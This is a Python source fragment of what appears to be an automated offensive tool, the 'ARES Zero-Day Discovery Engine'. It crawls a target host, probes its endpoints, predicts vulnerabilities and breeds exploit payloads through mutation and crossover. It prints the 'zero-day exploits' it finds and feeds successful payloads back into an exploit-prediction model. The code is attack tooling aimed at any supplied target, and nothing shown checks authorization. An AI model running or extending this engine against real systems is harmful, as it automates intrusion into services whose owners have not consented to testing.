            generation=parent.generation + 1,
        )
        return child

    def _crossover(self, p1: MutatedPayload, p2: MutatedPayload, gen: int) -> MutatedPayload:
        """Breed two payloads by combining their DNA."""
        if len(p1.dna) > 2 and len(p2.dna) > 2:
            split1 = random.randint(1, len(p1.dna) - 1)
            split2 = random.randint(1, len(p2.dna) - 1)
            dna = p1.dna[:split1] + p2.dna[split2:]
        else:
            dna = p1.dna

        return MutatedPayload(
            dna=dna,
            parent=f'{p1.parent}+{p2.parent}',
            mutations=p1.mutations + ['crossover'] + p2.mutations,
            generation=gen,
        )

    # ═══════════════════════════════════════════════════════════
    #  FULL HUNT — Run the complete zero-day discovery pipeline
    # ═══════════════════════════════════════════════════════════

    async def hunt(self, endpoints: dict = None) -> list[ZeroDayResult]:
        """Run the full zero-day discovery pipeline.

        1. Crawl target if no endpoints provided
        2. Probe target behavior
        3. Predict vulnerabilities
        4. Evolve exploits targeting predictions
        5. Return any zero-day discoveries
        """
        start = time.time()

        print(f'\n\033[91m{"="*60}\033[0m', flush=True)
        print(f'\033[91m  ARES ZERO-DAY DISCOVERY ENGINE\033[0m', flush=True)
        print(f'\033[91m  Target: {self.target}:{self.port}\033[0m', flush=True)
        print(f'\033[91m{"="*60}\033[0m\n', flush=True)

        # Crawl if no endpoints given
        if not endpoints:
            self._log('CRAWLING target...', '96')
            from scripts.autonomous_attack import crawl
            endpoints = await crawl(self.target, self.port)
            for ep, info in endpoints.items():
                self._log(f'  [{info.get("status", "?")}] {ep}', '92')

        # Phase 1: Probe
        probes = await self.probe_target(endpoints)
        self._log(f'Completed {len(probes)} probes', '90')

        # Phase 2: Predict
        predictions = await self.predict_vulnerabilities()
        self._log(f'{len(predictions)} vulnerability predictions', '90')

        # Phase 3: Evolve
        if predictions:
            population = await self.evolve_exploits(predictions, generations=15, population_size=30)
            self._log(f'Evolution complete. {len(self.discoveries)} zero-days found.', '90')

        elapsed = time.time() - start

        print(f'\n\033[91m{"="*60}\033[0m', flush=True)
        if self.discoveries:
            print(f'\033[92m  ZERO-DAY EXPLOITS DISCOVERED: {len(self.discoveries)}\033[0m', flush=True)
            for d in self.discoveries:
                print(f'\033[92m  🔥 {d.vuln_type}: {d.payload[:60]}\033[0m', flush=True)
                print(f'\033[92m     Endpoint: {d.endpoint}?{d.param}=\033[0m', flush=True)
                print(f'\033[92m     Mutations: {" → ".join(d.mutations_from_parent[:5])}\033[0m', flush=True)
                print(f'\033[92m     Parent: {d.parent_payload[:40]}\033[0m', flush=True)
        else:
            print(f'\033[93m  No zero-days discovered (target may be well-patched)\033[0m', flush=True)
        print(f'  Duration: {elapsed:.1f}s | Probes: {len(probes)} | '
              f'Predictions: {len(predictions)} | Generations: 15', flush=True)
        print(f'\033[91m{"="*60}\033[0m\n', flush=True)

        return self.discoveries

    def _save_discoveries(self):
        """Save discovered zero-days to disk AND feed back into exploit pattern model."""
        if self.discoveries:
            data = [d.__dict__ for d in self.discoveries]
            with open(self.data_dir / f'discoveries_{int(time.time())}.json', 'w') as f:
                json.dump(data, f, indent=2)

            # Feed discoveries back into the pattern DB as new training data
            # This is the flywheel: discoveries → patterns → better predictions → more discoveries
            if self.predictor:
                from engine.exploit_trainer import ExploitRecord
                for d in self.discoveries:
                    self.predictor.pattern_db.add(ExploitRecord(
                        edb_id=f'ARES-{int(d.discovery_time)}',
                        title=f'ARES Zero-Day: {d.vuln_type} on {d.endpoint}',
                        platform='web',
                        vuln_type=d.vuln_type,
                        payload_template=d.payload,
                        vulnerable_code_pattern=f'POST form field not whitelisted on {d.endpoint}',
                        technique=f'Discovered via mutation from {d.parent_payload}',
                        language='php',
                    ))
                self.predictor.pattern_db.save()
                # Retrain the model with new data
                if len(self.predictor.pattern_db.records) >= 5:
                    self.predictor.train_model(epochs=50)
                self._log(f'  Fed {len(self.discoveries)} new patterns into exploit model', '93')
